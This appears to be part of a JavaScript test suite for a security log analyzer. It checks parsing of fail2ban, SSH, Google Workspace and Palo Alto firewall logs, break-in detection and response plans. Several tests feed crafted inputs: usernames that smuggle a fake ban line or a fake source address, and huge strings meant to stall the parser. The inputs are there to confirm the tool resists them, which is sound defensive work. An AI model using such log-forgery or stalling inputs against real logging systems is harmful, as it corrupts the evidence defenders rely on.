  assert.deepEqual(repeated.lines,[1,2],'different times on one host still need separate questions; identical question is not duplicated');
  assert.equal(repeated.total,3);
  assert.equal(ownerQuestionDetails(user,events,[{id:'f',severity:3,evidence:[events[5]]}]),null);
});

const fbLine = (at, text, part = 'actions', level = 'NOTICE ') => `2026-11-30 ${at},123 fail2ban.${part.padEnd(16)}[812]: ${level} ${text}`;
const fbFound = (at, src, jail = 'sshd') => fbLine(at, `[${jail}] Found ${src} - 2026-11-30 ${at}`, 'filter', 'INFO   ');

test('fail2ban: reads its file and syslog, and never calls a noticed try a failed login', () => {
  const see = line => { const [e] = parseLogs(line).events; return e && [e.type, e.src, e.host, e.fields.jail, e.fields.again]; };
  assert.deepEqual(see(fbFound('08:12:04', '203.0.113.9')), ['Failed try noticed', '203.0.113.9', undefined, 'sshd', undefined]);
  assert.deepEqual(see(fbLine('08:12:05', '[sshd] Ban 203.0.113.9')), ['Address blocked', '203.0.113.9', undefined, 'sshd', undefined]);
  assert.deepEqual(see(fbLine('08:12:05', '[nginx-http-auth] Restore Ban 2001:db8::9')), ['Address blocked', '2001:db8::9', undefined, 'nginx-http-auth', true]);
  assert.deepEqual(see(fbLine('08:22:05', '[sshd] Unban 203.0.113.9')), ['Address unblocked', '203.0.113.9', undefined, 'sshd', undefined]);
  assert.deepEqual(see('Nov 30 08:12:05 web-01 fail2ban.actions[812]: NOTICE [sshd] Ban 203.0.113.9'), ['Address blocked', '203.0.113.9', 'web-01', 'sshd', undefined]);
  // Counted once already, not about an address, or not about one that was turned away.
  for (const text of ['[sshd] 203.0.113.9 already banned', '[sshd] Increase Ban 203.0.113.9 (2 # 0:20:00 -> 2026-11-30 08:32:05)', '[sshd] Ban nonsense', '[sshd] Ignore 10.0.0.5 by ip', "Jail 'sshd' started", '[sshd] Ban 203.0.113.9 and more'])
    assert.equal(see(fbLine('08:12:05', text))?.[0], 'Other fail2ban message', text);
  // Someone else's text can't pass as fail2ban's own line.
  assert.notEqual(parseLogs('Nov 30 08:12:05 web-01 sshd[9]: Invalid user fail2ban.actions[1]: NOTICE [sshd] Ban 198.51.100.7 from 203.0.113.9 port 5').events[0]?.parser, 'fail2ban');
  const e = parseLogs(fbFound('08:12:04', '203.0.113.9')).events[0];
  assert.notEqual(e.category, 'auth'); assert.equal(clockGroup(e.time), 'dated-local'); assert.equal(e.time.time % 1000, 123, 'preserve file-format comma milliseconds');
  const wrapped = one(J({log:fbFound('08:12:04','203.0.113.9'),stream:'stdout',time:'2026-11-30T13:12:04.456Z'}));
  assert.equal(wrapped.time.time,Date.UTC(2026,10,30,13,12,4,456), 'keep exact wrapper UTC rather than inner unknown zone');
  const badDate = fbFound('08:12:04', '203.0.113.9').replace('2026-11-30', '2026-02-30');
  assert.equal(parseLogs(badDate).events.length, 0); assert.equal(parseLogs(badDate).unparsed[0].raw, badDate); assert.match(describeEvent(e), /noticed a failed try from 203\.0\.113\.9/);
  const t = performance.now(); parseLogs(fbLine('08:12:05', '[sshd] Ban ' + '1.'.repeat(20000))); assert.ok(performance.now() - t < 250);
});

test('fail2ban: blocked strangers are good news, and one it never blocked is not', () => {
  const tries = (src, count) => Array.from({ length: count }, (_, i) => fbFound(`08:${String(10 + i).padStart(2, '0')}:00`, src)), ban = src => fbLine('09:00:00', `[sshd] Ban ${src}`);
  const blocked = analyze([...tries('203.0.113.9', 5), ban('203.0.113.9'), ban('198.51.100.7'), ...tries('192.0.2.5', 3)].join('\n')), good = shortAnswer(blocked);
  assert.deepEqual(blocked.findings.map(f => f.key).sort(), ['198.51.100.7', '203.0.113.9'], 'three tries are not enough to report');
  assert.deepEqual([good.level, good.title], ['low', 'Strangers tried to get in and were blocked']);
  assert.match(good.text, /blocked 2 addresses/); assert.match(good.next.join(' '), /Add your login log too/);
  const bad = shortAnswer(analyze([...tries('203.0.113.9', 12), ban('198.51.100.7')].join('\n')));
  assert.deepEqual([bad.level, bad.title], ['medium', 'Someone keeps trying, and isn\'t being blocked']); assert.match(bad.text, /never blocked 203\.0\.113\.9/);
  assert.notEqual(shortAnswer(analyze(ban('10.0.0.5'))).title, good.title, 'a computer on your own network is not a stranger');
});

test('fail2ban: a login from an address it had blocked is flagged only when the clocks prove the order', () => {
  const at = (time, text) => `Nov 30 ${time} web-01 ${text}`, ban = (time, src = '203.0.113.9') => at(time, `fail2ban.actions[812]: NOTICE [sshd] Ban ${src}`), login = (time, src = '203.0.113.9') => at(time, `sshd[9]: Accepted password for deploy from ${src} port 5 ssh2`);
  const r = analyze([ban('08:12:05'), login('09:12:05')].join('\n')), f = r.findings.find(x => x.rule.id === 'login-after-block');
  assert.ok(f); assert.deepEqual(f.evidence.map(e => e.n), [1, 2]); assert.match(f.title, /was blocked, then logged in as "deploy"/);
  assert.doesNotMatch(shortAnswer(r).title, /Strangers|no sign/);
  const isoLogin = '2026-11-30T09:12:05Z web-01 sshd[9]: Accepted password for deploy from 203.0.113.9 port 5 ssh2';
  for (const lines of [[login('07:12:05'), ban('08:12:05')], [ban('08:12:05'), login('09:12:05', '198.51.100.7')], [fbLine('08:12:05', '[sshd] Ban 203.0.113.9'), isoLogin]])
    assert.ok(!ids(analyze(lines.join('\n'))).includes('login-after-block'), lines.join());
  // With no shared clock it can't say which came first, but it doesn't call the address harmless either.
  assert.doesNotMatch(shortAnswer(analyze([fbLine('08:12:05', '[sshd] Ban 203.0.113.9'), isoLogin].join('\n'))).title, /Strangers/);
  // The same guesses then a login already have a finding, and stay one break-in.
  const wrong = Array.from({ length: 5 }, (_, i) => at(`08:12:0${i}`, `sshd[9]: Failed password for deploy from 203.0.113.9 port 5 ssh2`));
  const guessed = analyze([...wrong, ban('08:12:05'), login('08:13:05')].join('\n'));
  assert.ok(ids(guessed).includes('success-after-fail') && !ids(guessed).includes('login-after-block'));
  const only = shortAnswer(analyze([...wrong, ban('08:12:05')].join('\n')));
  assert.equal(only.title, 'Password guessing, but no sign it worked'); assert.doesNotMatch(only.text, /other thing/);
  // Guessed, blocked, and back hours later: one story.
  const back = analyze([...wrong, ban('08:12:05'), login('11:12:05')].join('\n')), answer = shortAnswer(back);
  assert.equal(answer.title, 'This looks like a break-in'); assert.match(narrate(back.storylines[0]).map(s => s.text ?? s).join(' '), /had blocked 203\.0\.113\.9, but deploy logged in/);
  assert.match(responsePlan(back.storylines[0]).map(p => p.text).join(' '), /Reset the password and sessions for deploy/);
});

test('fail2ban login proof is scoped to the same host, SSH jail and earlier timestamp', () => {
  const ban = (at, host = 'web-01', jail = 'sshd') => `Nov 30 ${at} ${host} fail2ban.actions[812]: NOTICE [${jail}] Ban 203.0.113.9`;
  const login = (at, host = 'web-01') => `Nov 30 ${at} ${host} sshd[9]: Accepted password for deploy from 203.0.113.9 port 5 ssh2`;
  const find = lines => analyze(lines.join('\n')).findings.find(f => f.rule.id === 'login-after-block');
  for (const b of [ban('08:12:05', 'db-02'), ban('08:12:05', 'web-01', 'nginx-http-auth'), ban('09:12:05'), fbLine('08:12:05', '[sshd] Ban 203.0.113.9')])
    assert.equal(find([b, login('09:12:05')]), undefined, b);
  const lines = [login('09:12:05'), ban('08:52:05'), ban('08:12:05'), ban('08:42:05', 'db-02'), ban('08:50:05', 'web-01', 'nginx-http-auth')];
  const r = analyze(lines.join('\n')), hit = r.findings.find(f => f.rule.id === 'login-after-block');
  assert.deepEqual(hit.evidence.map(e => e.n), [1, 2, 3]);
  assert.match(hit.summary, /2 times on web-01\. The SSH login came 20 min after the last block\. The block may have expired\./);
  const story = r.storylines.find(s => s.findings.some(f => f.id === hit.id));
  assert.match(narrate(story).map(s => s.text ?? s).join(' '), /deploy logged in from it later on web-01/);
  assert.match(responsePlan(story).map(p => p.text).join(' '), /Reset the password and sessions for deploy/);
  assert.deepEqual(extractIndicators([hit], {}).accounts, ['deploy']);
  assert.ok(attackPath(story).some(stop => stop.items.some(item => item.name === 'deploy' && item.did.some(d => d.id === hit.id))));
  const wrong = Array.from({length:5}, (_,i) => `Nov 30 07:12:0${i} db-02 sshd[9]: Failed password for deploy from 203.0.113.9 port 5 ssh2`);
  assert.deepEqual(find([...wrong, login('07:13:05','db-02'), ban('08:12:05'), login('09:12:05')]).evidence.map(e => e.n), [7,8]);
});

test('Google Workspace admin proof never substitutes the acting admin for an unknown affected account', () => {
  const rec = (action, params = {}, extra = {}) => google('admin', googleEvent(action, params), extra);
  for (const action of ['TURN_OFF_2_STEP_VERIFICATION', 'CREATE_USER', 'ASSIGN_ROLE', 'GRANT_ADMIN_PRIVILEGE']) {
    const e = one(J(rec(action)));
    assert.deepEqual([e.type,e.user,e.fields.target,e.outcome], ['Google Workspace activity','pat@corp.example',undefined,null]);
    assert.match(describeEvent(e), /affected account is not clear/);
    assert.deepEqual(googleRules(rec(action)), []);
  }
  const unknown = rec('ASSIGN_ROLE', {USER_EMAIL:'kim@corp.example'});
  const hit = analyze(J(unknown)).findings[0];
  assert.deepEqual([hit.key, hit.severity], ['kim@corp.example',3]);
  assert.doesNotMatch(hit.summary,/administrator/);
  assert.match(describeEvent(one(J(unknown))), /role not recorded/);
  const known = rec('ASSIGN_ROLE', {USER_EMAIL:'kim@corp.example',ROLE_NAME:'_SEED_ADMIN_ROLE'});
  assert.equal(analyze(J(known)).findings[0].severity,4);
  assert.match(describeEvent(one(J(known))), /kim@corp.example.*super administrator/);
  const noActor = rec('CREATE_USER',{USER_EMAIL:'kim@corp.example'},{actor:null});
  const anonymous = analyze(J(noActor)).findings[0];
  assert.equal(anonymous.key,'kim@corp.example');
  assert.equal(one(J(noActor)).user,undefined);
  assert.doesNotMatch(anonymous.summary,/Made by/);
  const off = rec('TURN_OFF_2_STEP_VERIFICATION',{USER_EMAIL:'kim@corp.example'});
  assert.equal(analyze(J(off)).findings[0].key,'kim@corp.example');
  const ambiguous = rec('ASSIGN_ROLE',{USER_EMAIL:'kim@corp.example',affected_email_address:'lee@corp.example',ROLE_NAME:'_SEED_ADMIN_ROLE'});
  assert.deepEqual(googleRules(ambiguous),[]);
  assert.deepEqual(googleRules(google('login',googleEvent('2sv_disable',{USER_EMAIL:'kim@corp.example',affected_email_address:'lee@corp.example'}))),[]);
  const repeated = rec('ASSIGN_ROLE',{USER_EMAIL:'kim@corp.example',ROLE_NAME:'_SEED_ADMIN_ROLE'});
  repeated.events[0].parameters.push({name:'USER_EMAIL',value:'lee@corp.example'});
  assert.deepEqual(googleRules(repeated),[]);
  const wrongRole = rec('ASSIGN_ROLE',{USER_EMAIL:'kim@corp.example',ROLE_NAME:'_SEED_ADMIN_ROLE'});
  wrongRole.events[0].parameters.push({name:'ROLE_NAME',value:'custom role'});
  assert.equal(analyze(J(wrongRole)).findings[0].severity,3);
  assert.equal(one(J(google('constructor',googleEvent('ASSIGN_ROLE')))).type,'Google Workspace activity');
});

// Palo Alto firewalls: comma lists in the default syslog order.
const palo = (kind, sub, rest, at = '02:13:04', head = 'Dec 24 02:13:05 PA1 ') => `${head}1,2026/12/24 ${at},007951000000001,${kind},${sub},2562,2026/12/24 ${at},${rest}`;
const paloFlow = (kind, sub, src, dst, port, action, more = '') => palo(kind, sub, `${src},${dst},0.0.0.0,0.0.0.0,rule-1,,,ssl,vsys1,trust,untrust,e1,e2,log,,1,1,5000,${port},0,0,0x0,tcp,${action}${more}`);
const paloVpn = (id, status, at, { user = 'bob', src = '203.0.113.9', inside = '0.0.0.0' } = {}) => palo('GLOBALPROTECT', '0', `vsys1,${id},login,LDAP,,${user},US,,${src},0.0.0.0,${inside},0.0.0.0,,,6.2,Windows,,1,,,,${status},,0,,0,vpn`, at);
const paloSays = (text, at) => palo('SYSTEM', 'auth', `,auth,,0,0,general,medium,"${text}",1,0x0`, at);

test('Palo Alto: every way a line can start is read, and clocks stay honest', () => {
  const rest = ',general,,0,0,general,informational,"Saved, and ""done""",1,0x0', clock = line => { const e = one(line); return [e.parser, e.host, e.time.clock, new Date(e.time.time).toISOString()]; };
  const local = '2026-12-24T02:13:04.000Z';
  assert.deepEqual(clock(palo('SYSTEM', 'general', rest)), ['paloalto', 'PA1', 'local', local]);
  assert.deepEqual(clock(palo('SYSTEM', 'general', rest, undefined, '<14>1 2026-12-24T02:13:05-06:00 PA1 - - - - ')), ['paloalto', 'PA1', 'local', local]);
  assert.deepEqual(clock(palo('SYSTEM', 'general', rest, undefined, '')), ['paloalto', '007951000000001', 'local', local]);
  assert.deepEqual(clock(palo('SYSTEM', 'general', `${rest},0,0,0,0,,PA1,,,2026-12-24T02:13:04.500-06:00`)), ['paloalto', 'PA1', 'abs', '2026-12-24T08:13:04.500Z']);
  assert.equal(clock(palo('SYSTEM', 'general', `${rest},0,0,0,0,,PA1,,,2026-12-20T02:13:04.500-06:00`))[2], 'local', 'a different clock time is not believed');
  assert.equal(one(palo('SYSTEM', 'general', rest)).fields.message, 'Saved, and "done"');
  assert.notEqual(one('1,2026/12/24 02:13:04,x,NOTES,a,b')?.parser, 'paloalto');
});

test('Palo Alto: one login or wrong password counts once, and a typed name cannot fake its address', () => {
  const types = lines => parseLogs(lines.join('\n')).events.map(e => e.type), wrong = (user, from) => `failed authentication for user '${user}'.  Reason: Invalid username/password. auth profile 'x', vsys 'vsys1', From: ${from}.`;
  assert.deepEqual(types([paloVpn('portal-auth', 'success', '02:13:04'), paloVpn('gateway-auth', 'success', '02:13:05'), paloVpn('gateway-connected', 'success', '02:13:06', { inside: '10.9.0.4' }), paloVpn('gateway-logout', 'success', '03:00:00'), paloVpn('gateway-connected', 'success', '03:01:00')]),
    ['Successful login', 'Routine message', 'VPN address given', 'Session closed', 'Successful login']);
  assert.deepEqual(types([paloVpn('portal-auth', 'failure', '02:13:04'), paloSays(wrong('bob', '203.0.113.9'), '02:13:04'), paloVpn('portal-auth', 'failure', '02:13:06')]), ['Failed login', 'Routine message', 'Failed login']);
  assert.deepEqual(types([paloSays(wrong('bob', '203.0.113.9'), '02:13:04'), paloSays(wrong('bob', '203.0.113.9'), '02:13:05')]), ['Failed login', 'Failed login'], 'two real tries');
  const see = text => { const e = one(paloSays(text)); return [e.type, e.user, e.src]; };
  assert.deepEqual(see(wrong("x'. From: 10.0.0.1.", '203.0.113.9')), ['Failed login', "x'. From: 10.0.0.1.", '203.0.113.9']);
  assert.deepEqual(see('User admin logged in via Web from 203.0.113.9 using https'), ['Successful login', 'admin', '203.0.113.9']);
  assert.deepEqual(see('User admin logged in via CLI from Console'), ['Successful login', 'admin', undefined]);
  assert.deepEqual(see('User admin logged out via Web from 203.0.113.9'), ['Session closed', 'admin', '203.0.113.9']);
  assert.equal(one(paloVpn('gateway-auth', '', '02:13:04')).type, 'Other Palo Alto event', 'no recorded result is not a login');
});

test('GlobalProtect assignment proof is earlier, scoped and independent of import order', () => {
  const connect = (at, options = {}) => paloVpn('gateway-connected','success',at,{inside:'10.9.0.4',...options});
  const traffic = (at, user='bob', address='10.9.0.4') => paloFlow('TRAFFIC','end',address,'10.0.5.10',443,'allow').replaceAll('02:13:04',at).replace('rule-1,,,ssl',`rule-1,${user},,ssl`);
  const threat = paloFlow('THREAT','vulnerability','10.9.0.4','10.0.5.10',443,'alert',',,Example alert,any,critical,client-to-server').replaceAll('02:13:04','02:13:05');
  const close = paloVpn('gateway-logout','success','02:13:06',{inside:'10.9.0.4'});
  const log=[
    traffic('02:13:07'), traffic('02:13:03'), connect('02:13:04'), traffic('02:13:04'),
    traffic('02:13:05'), traffic('02:13:05','alice'), traffic('02:13:05').replace('vsys1','vsys2'),
    traffic('02:13:05').replace('007951000000001','007951000000002'), threat, close,
    traffic('02:13:05').replace('007951000000001','0'), traffic('02:13:05').replace('vsys1','-')
  ];
  const r=parseLogs(log.join('\n')), linked=r.events.filter(e=>e.fields.paloVpnLease);
  assert.deepEqual(r.unparsed, []);
  assert.deepEqual(linked.map(e=>[e.n,e.fields.paloVpnLease]),[[5,3],[9,3]]);
  assert.equal(linked[1].user,undefined,'an alert need not invent a user');
  assert.equal(r.events[2].paloVpnAuth,3);
  assert.deepEqual(r.events.filter(compile('paloserial:=007951000000001 palovsys:=vsys1')).map(e=>e.n),[1,2,3,4,5,6,9,10]);
  const zero=connect('02:13:04',{inside:'0.0.0.0'});
  assert.equal(one(zero).fields.address,undefined);
  assert.equal(parseLogs([zero,traffic('02:13:05','bob','0.0.0.0')].join('\n')).events.at(-1).fields.paloVpnLease,undefined);
  const v6=connect('02:13:04',{src:'0.0.0.0',inside:'0.0.0.0'}).replace('0.0.0.0,0.0.0.0,0.0.0.0,0.0.0.0','0.0.0.0,2001:db8::8,0.0.0.0,fd00::4');
  const dual=parseLogs([v6,traffic('02:13:05','bob','fd00::4')].join('\n')).events;
  assert.deepEqual([dual[0].src,dual[0].fields.address,dual[1].fields.paloVpnLease],['2001:db8::8','fd00::4',1]);
});

test('GlobalProtect reused addresses, simultaneous boundaries and incomparable clocks never guess a session', () => {
  const connect=(at,options={})=>paloVpn('gateway-connected','success',at,{inside:'10.9.0.4',...options});
  const close=(at,options={})=>paloVpn('gateway-logout','success',at,{inside:'10.9.0.4',...options});
  const flow=(at,user='')=>paloFlow('TRAFFIC','end','10.9.0.4','10.0.5.10',443,'allow').replaceAll('02:13:04',at).replace('rule-1,,,ssl',`rule-1,${user},,ssl`);
  const proof=rows=>parseLogs(rows.join('\n')).events.filter(e=>e.type==='Firewall allow').map(e=>e.fields.paloVpnLease);
  const alice={user:'alice',src:'203.0.113.10'};
  assert.deepEqual(proof([connect('02:13:04'),flow('02:13:05'),connect('02:13:06',alice),flow('02:13:07','bob'),close('02:13:08',alice),flow('02:13:08','bob'),flow('02:13:09','bob')]),[1,undefined,undefined,1],'overlap has an uncertain equal-time logout boundary');
  assert.deepEqual(proof([connect('02:13:04'),close('02:13:06'),connect('02:13:06'),flow('02:13:07')]),[undefined],'simultaneous logout and connection cannot prove which remains');
  assert.deepEqual(proof([connect('02:13:04'),flow('02:13:05'),close('02:13:06',{src:'0.0.0.0',inside:'0.0.0.0'}),flow('02:13:07')]),[1,undefined],'missing logout address cannot keep a stale attribution');
  const failedClose=paloVpn('gateway-logout','failure','02:13:06',{inside:'10.9.0.4'});
  assert.equal(one(failedClose).type,'VPN logout recorded');
  assert.match(describeEvent(one(failedClose)),/failure.*does not confirm the session closed/);
  assert.deepEqual(proof([connect('02:13:04'),failedClose,flow('02:13:07')]),[undefined],'unconfirmed logout creates an uncertainty boundary, not a confirmed end');
  const abs=(row,at)=>row+`,2026-12-24T${at}.100Z`;
  assert.deepEqual(proof([connect('02:13:04'),abs(flow('02:13:05'),'02:13:05')]),[undefined]);
  assert.deepEqual(proof([connect('02:13:04'),abs(connect('02:13:06',alice),'02:13:06'),flow('02:13:07')]),[undefined],'incomparable competing assignments remain uncertain');
  assert.deepEqual(proof([abs(connect('02:13:04'),'02:13:04'),abs(flow('02:13:05'),'02:13:05')]),[1]);
  const sequence=parseLogs([paloVpn('portal-auth','success','02:13:01'),paloVpn('portal-auth','success','02:13:02'),connect('02:13:04'),flow('02:13:05')].join('\n')).events;
  assert.equal(sequence[2].paloVpnAuth,undefined,'two incomplete auth sequences cannot identify which one connected');
  assert.equal(sequence[3].fields.paloVpnLease,3,'only the gateway assignment is known');
});

test('Palo Alto: connections, attacks, spyware and quiet logs', () => {
  const flow = (src, dst, action) => { const e = one(paloFlow('TRAFFIC', 'end', src, dst, 443, action)); return [e.type, e.fields.dport, Boolean(e.fields.inbound)]; };
  assert.deepEqual(flow('203.0.113.9', '10.0.5.10', 'allow'), ['Firewall allow', 443, true]);
  assert.deepEqual(flow('10.0.4.15', '203.0.113.9', 'allow'), ['Firewall allow', 443, false]);
  for (const action of ['deny', 'drop', 'drop ICMP', 'reset-both']) assert.equal(flow('203.0.113.9', '10.0.5.10', action)[0], 'Firewall deny');
  assert.equal(one(paloFlow('TRAFFIC', 'end', 'nonsense', '10.0.5.10', 443, 'allow')).type, 'Other Palo Alto event');
  const seen = (sub, src, dst, severity, action = 'alert') => ids(analyze(paloFlow('THREAT', sub, src, dst, 443, action, `,,Made-up threat(1),any,${severity},client-to-server`)));
  assert.ok(seen('vulnerability', '203.0.113.9', '10.0.5.10', 'critical').includes('ids-attack')); assert.deepEqual(seen('vulnerability', '203.0.113.9', '10.0.5.10', 'high'), []);
  assert.deepEqual(seen('spyware', '10.0.5.10', '203.0.113.9', 'high', 'reset-both'), ['ids-infected']); assert.deepEqual(seen('spyware', '10.0.5.10', '203.0.113.9', 'informational'), []);
  const save = (did, path, result = 'Succeeded') => analyze(palo('CONFIG', '0', `10.0.4.10,,${did},admin,Web,${result},${path},1,0x0`));
  assert.deepEqual(ids(save('delete', ' shared log-settings syslog to-log-server')), ['palo-logging-saved']);
  for (const quiet of [save('set', ' shared log-settings syslog to-log-server'), save('delete', ' vsys vsys1 address log-settings-pc'), save('delete', ' shared log-settings syslog x', 'Failed')]) assert.deepEqual(ids(quiet), []);
  for (const path of [' mgt-config users helper permissions role-based superuser', "/config/mgt-config/users/entry[@name='helper']/permissions/role-based/superuser"]) {
    const r = save('set', path), e = r.events[0];
    assert.deepEqual([e.type, e.user, e.src, e.fields.target, e.fields.group], ['Firewall account change saved', 'admin', '10.0.4.10', 'helper', 'full admin']);
    assert.deepEqual(ids(r), ['palo-account-saved']); assert.deepEqual(commandsFor('disable', 'helper', r.events), [], 'candidate edit alone does not authorize deletion');
  }
  assert.equal(save('delete', ' mgt-config users helper').events[0].type, 'Firewall setting change saved');
});

test('Palo Alto configuration requests, saved edits and commit records have distinct evidence', () => {
  const row = (did, result, path, at) => palo('CONFIG', '0', `10.0.4.10,,${did},admin,Web,${result},${path},1,0x0`, at);
  const account = 'mgt-config users helper permissions role-based superuser', logging = 'shared log-settings syslog receiver';
  const rows = [
    row('set', 'Submitted', account, '02:13:04'),
    row('delete', 'Submitted', logging, '02:13:05'),
    row('set', 'Failed', account, '02:13:06'),
    row('set', 'Unauthorized', account, '02:13:07'),
    row('set', '', account, '02:13:08'),
    row('set', 'Succeeded', account, '02:13:09'),
    row('delete', 'Succeeded', logging, '02:13:10'),
    row('commit', 'Succeeded', '', '02:13:11'),
    row('set', 'Succeeded', 'vsys vsys1 address printer', '02:13:12'),
    row('unknown', 'Succeeded', account, '02:13:13')
  ];
  const r=analyze(rows.join('\n')), e=r.events, by=id=>r.findings.find(f=>f.rule.id===id);
  assert.deepEqual(r.unparsed, []);
  assert.deepEqual(ids(r).sort(), ['palo-account-saved','palo-logging-saved']);
  assert.deepEqual(by('palo-account-saved').evidence.map(x=>x.n), [6]);
  assert.deepEqual(by('palo-logging-saved').evidence.map(x=>x.n), [7]);
  assert.deepEqual(r.storylines, [], 'candidate edits cannot prove a break-in');
  assert.deepEqual(e.slice(0,5).map(x=>x.type), Array(5).fill('Firewall configuration action'));
  assert.deepEqual(e.slice(0,5).map(x=>x.outcome), [null,null,'failure','failure',null]);
  assert.equal(e[7].type, 'Firewall configuration action', 'a successful commit alone does not establish which edits it included');
  assert.equal(e[9].type, 'Firewall configuration action', 'an unknown successful command is not assumed to edit settings');
  assert.equal(e[4].fields.paloConfigResult, undefined);
  assert.match(describeEvent(e[0]), /Submitted.*does not confirm which settings are active/);
  assert.match(describeEvent(e[4]), /no result recorded/);
  assert.match(describeEvent(e[5]), /saved an edit.*may not be active/);
  assert.match(describeEvent(e[6]), /saved a firewall setting edit.*may not be active/);
  assert.match(describeEvent(e[7]), /commit.*Succeeded.*does not confirm which settings are active/);
  assert.equal(shortAnswer(r).title, 'Firewall edits worth checking');
  assert.match(shortAnswer(r).text, /not proof of active settings/);
  assert.deepEqual(e.filter(compile('paloconfigresult:=Submitted')).map(x=>x.n), [1,2]);
  assert.deepEqual(e.filter(compile('paloconfigresult:=Succeeded')).map(x=>x.n), [6,7,8,9,10]);
  assert.deepEqual(e.filter(compile('cmd:"mgt-config users helper"')).map(x=>x.n), [1,3,4,5,6,10]);
  assert.equal(eventFieldFilter(e[0], 'paloConfigResult', 'Submitted'), 'paloconfigresult:Submitted');
  assert.equal(eventFieldFilter(e[4], 'paloConfigResult', undefined), null);
  assert.deepEqual(commandsFor('disable','helper',e), []);
  const plan = responsePlan({ src: '10.0.4.10', also: [], findings: r.findings });
  assert.ok(plan.every(p => !p.commands.length && ['preserve','recover'].includes(p.phase)));
  assert.match(plan.map(p=>p.text).join(' '), /running firewall settings.*running firewall logging settings/);
  assert.doesNotMatch(describeEvent(one(palo('CONFIG','0',''))), /undefined/);
  const repeated = analyze([rows[5], rows[5], rows[6]].join('\n'));
  assert.match(shortAnswer(repeated).text, /3 saved configuration changes/);
  const login = paloSays('User helper logged in via Web from 203.0.113.40 using https', '02:14:00');
  assert.ok(!analyze([...rows,login].join('\n')).storylines.some(s=>s.handoffs?.length), 'no hand-off inferred from a saved edit');
});

test('Palo Alto: made-up lines meant to stall the page stay quick', () => {
  for (const line of ['1,2026/12/24 02:13:04,'.repeat(8000), ','.repeat(100000), palo('SYSTEM', 'auth', '"'.repeat(100000)), paloSays("failed authentication for user '".repeat(4000)), paloSays(`failed authentication for user '${"'. From: 1".repeat(8000)}`), palo('CONFIG', '0', `10.0.4.10,,set,a,Web,Succeeded,${"/entry[@name='".repeat(5000)}`)]) {
    const t = performance.now(); parseLogs(line); const ms = performance.now() - t; assert.ok(ms < 250, `${Math.round(ms)} ms: ${line.slice(0, 60)}`);
  }
});

test('a guessed VPN password, a sweep, an attack and an infected server are one break-in', () => {
  const c = caseOf('paloalto'), s = c.storylines[0];
  assert.deepEqual(c.unparsed, []); assert.equal(shortAnswer(c).title, 'This looks like a break-in'); assert.equal(c.storylines.length, 1);
  assert.deepEqual([s.src, ...s.also].slice(0, 2), ['203.0.113.80', '10.9.0.23']);
  for (const id of ['success-after-fail', 'port-sweep', 'ids-attack', 'ids-infected']) assert.ok(s.findings.some(f => f.rule.id === id), id);
  assert.match(responsePlan(s).map(p => p.text).join('\n'), /End the VPN session that used 10\.9\.0\.23 only if the recorded assignment and unauthorized use are confirmed/);
  const proved=s.findings.flatMap(f=>f.evidence).filter(e=>e.src==='10.9.0.23');
  assert.ok(proved.length && proved.every(e=>e.fields.paloVpnLease));
  const assignment=c.events.find(e=>e.n===proved[0].fields.paloVpnLease);
  assert.equal(assignment.fields.address,'10.9.0.23');
  assert.equal(assignment.paloVpnAuth,s.findings.find(f=>f.rule.id==='success-after-fail').evidence.at(-1).n);
  const foreign=analyze(example('paloalto').split('\n').map(line=>/,TRAFFIC,|,THREAT,/.test(line)&&line.includes(',10.9.0.23,')?line.replace('007951000000001','007951000000002'):line).join('\n'));
  assert.ok(!foreign.storylines.some(x=>x.src==='203.0.113.80'&&x.also.includes('10.9.0.23')),'matching account name on another serial cannot prove the VPN handoff');
  assert.deepEqual(attackPath(s).flatMap(p => p.items.filter(i => i.name === 'PA-CLINIC').flatMap(i => i.did)), [], 'the firewall was not the one attacked');
  for (const e of c.events) assert.doesNotMatch(describeEvent(e), /undefined/);
});

test('Palo Alto malformed or conflicting high-resolution times cannot crash or invent a clock', () => {
  const rest = ',general,,0,0,general,informational,"Saved, and ""done""",1,0x0,0,0,0,0,,PA1,,,';
  const valid = '2026-12-24T02:13:04.500-06:00';
  const bad = ['2026-99-99T02:13:04.500-06:00','2026-12-24T02:13:04.500-99:99','2026-02-30T02:13:04.500-06:00','2026-12-24T25:13:04.500-06:00'];
  for (const malformed of bad) {
    const raw = palo('SYSTEM','general',rest + malformed);
    const r = parseLogs(raw + '\n' + palo('SYSTEM','general',rest + valid));
    assert.deepEqual(r.events.map(e => [e.n,e.time.clock]), [[1,'local'],[2,'abs']],malformed);
    assert.equal(r.unparsed.length,0);
  }
  assert.equal(one(palo('SYSTEM','general',rest + valid + ',2026-12-24T02:13:04.500+03:00')).time.clock,'local');
  assert.equal(one(palo('SYSTEM','general',rest + valid + ',' + valid)).time.clock,'abs');
  assert.equal(one(palo('SYSTEM','general',rest + '2026-12-24T02:13:04.500Z')).time.clock,'abs');
  const raw = [palo('SYSTEM','general',rest + valid).replaceAll('2026/12/24','2026/02/30'),palo('SYSTEM','general',',general,,0,0,general,informational,"unfinished'),palo('TRAFFIC','end','203.0.113.9,10.0.5.10,' + 'x'.repeat(21000))].join('\n');
  const r = parseLogs(raw + '\n' + palo('SYSTEM','general',rest + valid));
  assert.deepEqual(r.unparsed.map(e=>e.n),[1,2,3]);
  assert.deepEqual(r.events.map(e=>e.n),[4]);
});

test('Palo Alto traffic and threat pivots use recorded rule, application, serial, system and zones only', () => {
  const flow = (kind, opts = {}) => {
    const fields = ['203.0.113.9','10.0.5.10','0.0.0.0','0.0.0.0',opts.rule ?? 'Review "main": \\ group','','',opts.app ?? 'ssl',opts.vsys ?? 'vsys1',opts.from ?? 'trust',opts.to ?? 'untrust','e1','e2','log','','1','1','5000','443','0','0','0x0','tcp',kind === 'TRAFFIC' ? 'allow' : 'alert'];
    if (kind === 'THREAT') fields.push('','',opts.alert ?? 'Training alert','any','critical','client-to-server');
    return palo(kind,kind === 'TRAFFIC' ? 'end' : 'vulnerability',fields.map(x => /[",]/.test(x) ? '"' + x.replaceAll('"','""') + '"' : x).join(',')).replace('007951000000001', opts.serial ?? '007951000000001');
  };
  const events = parseLogs([flow('TRAFFIC'),flow('THREAT'),flow('THREAT',{serial:'007951000000002'}),flow('TRAFFIC',{rule:'Review other',vsys:'vsys2',app:'web-browsing',from:'other',to:'trust'}),flow('THREAT',{alert:'',rule:'-',app:'-',vsys:'-',from:'-',to:'-'}),forti('traffic','forward','srcip=203.0.113.9 dstip=10.0.5.10 dstport=443 action="accept" policyid=7')].join('\n')).events;
  const match = q => events.filter(compile(q)).map(e => e.n), e = events[0];
